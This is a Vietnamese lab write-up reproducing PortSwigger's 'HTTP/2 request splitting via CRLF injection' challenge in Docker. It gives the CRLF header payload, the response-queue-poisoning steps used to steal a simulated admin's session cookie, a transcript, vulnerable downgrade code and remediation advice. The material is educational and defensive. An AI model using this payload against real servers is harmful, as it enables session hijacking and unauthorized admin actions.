# Lab: HTTP/2 request splitting via CRLF injection (Bản tiếng Việt)

> **PortSwigger Web Security Academy — PRACTITIONER** · tái hiện white-box (Python + front-end HTTP/2 thật + Docker)
>
> **Format lab gốc:** `https://YOUR-LAB-ID.web-security-academy.net/`
> **Mục tiêu:** dùng một **CRLF injection** (tiêm CRLF) trong header HTTP/2 để chẻ request đã bị hạ cấp thành hai request, **đầu độc hàng đợi phản hồi** (response queue poisoning), đánh cắp session cookie mới của admin, rồi xóa `carlos`.

Bản tái hiện thực hành, white-box: front-end là một **máy chủ HTTP/2 thật**
(hyper-h2) tự **hạ cấp (downgrade)** xuống HTTP/1.1 và **không vệ sinh (sanitize)
giá trị header đến** — ký tự xuống dòng trong giá trị header sống sót qua quá
trình hạ cấp.

---

## 1. Chạy nhanh (TL;DR)

```bash
docker compose up --build
```

| Service | URL | Vai trò |
|---|---|---|
| `frontend` | chỉ HTTP/2 (h2c) trên **:3700** | hạ cấp H2→H1, không vệ sinh header |
| `backend` | nội bộ (`backend:3001`) | admin `/admin`, `/admin/delete`, endpoint 404 `/x`, admin ghost đăng nhập |

Không cần exploit server — mục tiêu là **bắt cóc session** (session capture), không phải XSS.

```bash
python tests/verify_crlf.py         # chuỗi tấn công đầy đủ (cần Python có thư viện `h2`)
docker compose logs -f backend      # xem admin ghost trả 302 mỗi 10 giây
```

---

## 2. Thử thách

HTTP/2 cấm ký tự xuống dòng thô trong giá trị header, và một ngăn xếp (stack)
chuẩn mực sẽ từ chối chúng. Front-end của chúng ta thì không vệ sinh header,
rồi hạ cấp:

```
GET /x HTTP/2
Host: academy.lvh.me:3700
foo: bar\r\n                    ← CRLF sống sót qua quá trình hạ cấp
    \r\n
    GET /x HTTP/1.1\r\n
    Host: YOUR-LAB-ID...

```

Khi quá trình hạ cấp nối thêm `\r\n\r\n` cuối cùng, các byte do CRLF chèn vào
chẻ request H1 thành **hai request hoàn chỉnh**:

```
GET /x HTTP/1.1\r\nHost: …\r\nfoo: bar          ← request 1
\r\n
GET /x HTTP/1.1\r\nHost: …\r\n\r\n              ← request 2 (bị smuggle!)
```

Front-end forward **cả hai** lên kết nối upstream dùng chung. ***Hàng đợi phản
hồi*** (response queue) giờ chứa thêm một phản hồi (cho request bị smuggle —
smuggled request). Người gọi tiếp theo trên kết nối đó sẽ nhận *phản hồi đó*
thay vì phản hồi của chính mình — và admin của lab đăng nhập mỗi ~10 giây, nên
**302 + `Set-Cookie: session=…` mới** của họ chính là thứ attacker nhận được.
Cookie đó mở khóa `/admin` và `/admin/delete?username=carlos`.

---

## 3. Giải từng bước (bám sát solution chính thức)

### Bước 1 — đầu độc hàng đợi phản hồi

Gửi `GET /x` (luôn trả 404) kèm một header HTTP/2 phụ có **giá trị** chứa
request bị smuggle do CRLF chẻ ra:

```
GET /x HTTP/2
Host: academy.lvh.me:3700
foo: bar\r\n\r\nGET /x HTTP/1.1\r\nHost: YOUR-LAB-ID.web-security-academy.net
```

Quá trình hạ cấp nối thêm `\r\n\r\n`, nên phần bị smuggle trở thành một request
hoàn chỉnh. Hàng đợi phản hồi giờ có thêm một 404 xếp hàng cho người gọi tiếp
theo. Request đầu tiên của bạn vẫn nhận được 404 của chính mình.

### Bước 2 — chờ và lấy

Bot admin "ghost" (admin ảo) đặt một session cookie mới lên mọi kết nối
upstream đang hoạt động mỗi `ADMIN_INTERVAL` giây. Cứ tiếp tục gửi `GET /x`:

```
…fetch #1: 404
…fetch #2: 404
…fetch #3: 302   ← phản hồi admin bị XẾP HÀNG rò ra ngoài!
   Set-Cookie: session=admin-…
```

Hầu hết lần thử trả về 404 của chính bạn; một `302` (hoặc bất kỳ non-404 nào)
nghĩa là bạn đã bắt được một phản hồi dành cho admin — session cookie mới sau
đăng nhập của họ. (Nếu không bao giờ nhận được, hãy gửi ~10 request bình thường
để xoay vòng kết nối, đúng như gợi ý chính thức.)

### Bước 3 — dùng cookie

```
GET /admin HTTP/2
Cookie: session=admin-…
→ 200, admin panel (link Delete)

GET /admin/delete?username=carlos HTTP/2
Cookie: session=admin-…
→ 200 "carlos deleted!"
```

Load lại trang `/` — banner solved.

Transcript thô ([evidence/raw-crlf-transcript.txt](evidence/raw-crlf-transcript.txt)):

```text
[0] GET /x + foo: bar\r\n\r\nGET /x …          -> 404 (request của chính mình; phần smuggle bị xếp hàng)
[1] fetch x12 mỗi lần GET /x                   -> fetch #1..5: 404
[2] fetch #6                                   -> 302  <- phản hồi admin bị xếp hàng rò ra!
      Set-Cookie: session=admin-d068dcffc04392e4; HttpOnly
[3] GET /admin  (cookie đánh cắp)              -> 200 admin panel (link Delete)
[4] GET /admin/delete?username=carlos (cookie) -> 200 "carlos deleted!"
[5] GET /                                      -> 200 solved banner
```

---

## 4. White-box: code lỗ hổng trông thế nào

Toàn bộ trong [`frontend.py`](frontend.py) và [`backend.py`](backend.py).

**Không vệ sinh header + CRLFCRLF cuối cùng** (`frontend.py` → `downgrade`):

```python
for name, value in h1:
    req += f"{name}: {value}\r\n"      # giá trị được copy nguyên văn (CRLF sống sót)
return req.encode("latin-1") + b"\r\n" # CRLFCRLF cuối cùng chốt khối header
```

**Upstream dùng chung + một phản hồi cho một request** (`frontend.py` → handle):
mỗi kết nối H2 sở hữu một kết nối back-end, và mỗi request được forward chỉ đọc
đúng một phản hồi — phản hồi thừa do request bị smuggle tạo ra vì thế được
**phục vụ cho request kế tiếp của attacker** (đầu độc hàng đợi).

**Admin ghost** (`backend.py` → `admin_ghost_timer`): mô hình hóa việc admin của
lab đăng nhập định kỳ trên upstream dùng chung; 302 được chèn mang một
`Set-Cookie: session=admin-…` mới.

**Các endpoint 404** (`/x` và `/hopefully404`) cho attacker những điểm đánh dấu
ổn định: request của bạn là 404, còn *bất kỳ thứ gì khác* là một phản hồi đã
bị bắt.

**Luồng dữ liệu của tấn công:**

```
attacker (H2)
   │ GET /x  +  foo: bar\r\n\r\nGET /x HTTP/1.1\r\nHost: …\r\n
   ▼
frontend downgrade →  HAI request H1 hoàn chỉnh trên upstream dùng chung
   │   (request thứ hai riêng tư với kết nối — phần "bị smuggle")
   ▼
backend trả lời cả hai → hàng đợi phản hồi có THÊM một phản hồi
   ▼  (admin ghost 302 rơi vào cùng hàng đợi mỗi ~10s)
attacker tiếp tục gửi GET /x → cuối cùng nhận được 302 + cookie bị XẾP HÀNG
   ▼
GET /admin (cookie) → 200 → GET /admin/delete?username=carlos → solved
```

---

## 5. Ghi chú & trung thực

- **Đầu độc hàng đợi phản hồi (response queue poisoning) ≠ đầu độc cache
  (cache poisoning).** Không có gì bị cache; front-end chỉ gán nhầm một phản
  hồi đang xếp hàng cho request sai.
- **Validation của hyper-h2 bị tắt** (validation và normalization header đến)
  để tái hiện "không vệ sinh header đến một cách đầy đủ" — front-end của lab
  chấp nhận CRLF trong giá trị header; một ngăn xếp HTTP/2 đúng đắn sẽ từ chối
  chúng. Đây là bản tái hiện trung thực của lỗ hổng.
- **Admin được mô phỏng** (không có bot thật): bộ sinh 302 ghost mô hình hóa
  nhịp đăng nhập của admin lab trên kết nối dùng chung (xem `backend.py`).
- Kết nối bị reset mỗi 10 request trong lab thật; ở đây mỗi kết nối H2 sở hữu
  upstream của riêng nó, nên một kết nối client mới = một hàng đợi mới.

---

## 6. Cách khắc phục

| Tầng | Hành vi lỗ hổng | Khắc phục |
|---|---|---|
| Xử lý header | ký tự xuống dòng trong giá trị header sống sót qua hạ cấp | từ chối CR/LF trong giá trị header H2 ngay tại biên |
| Hạ cấp (downgrade) | nối `\r\n\r\n` sau (có thể đã bị chẻ) phần headers | lắp ghép từ field H2 có kiểu, không bao giờ từ văn bản thô |
| Upstream | một kết nối dùng chung, gán nhầm một-phản-hồi-mỗi-request | đối chiếu phản hồi với request; đóng các kết nối mơ hồ |
| Xác thực | admin panel tin cookie session bearer trên HTTP rõ ràng | buộc session đi qua TLS, xoay vòng, thời hạn ngắn nhất |

---

## 7. Checklist học tập

- [ ] Giải thích vì sao `bar\r\n\r\nGET /x…` trong một giá trị header chẻ request sau hạ cấp.
- [ ] Giải thích vì sao phản hồi thừa bị *xếp hàng* và được phục vụ cho request kế tiếp.
- [ ] Bắt được 302 `Set-Cookie` của admin trên hàng đợi bị đầu độc.
- [ ] Truy cập `/admin` và xóa `carlos` bằng cookie đánh cắp được.

---

*Tái hiện white-box cho bộ [PortSwigger Labs write-ups](../../README.md). Nguồn: PortSwigger Web Security Academy — [HTTP/2 request splitting via CRLF injection](https://portswigger.net/web-security/request-smuggling/http2/lab-http2-request-splitting-via-crlf-injection).*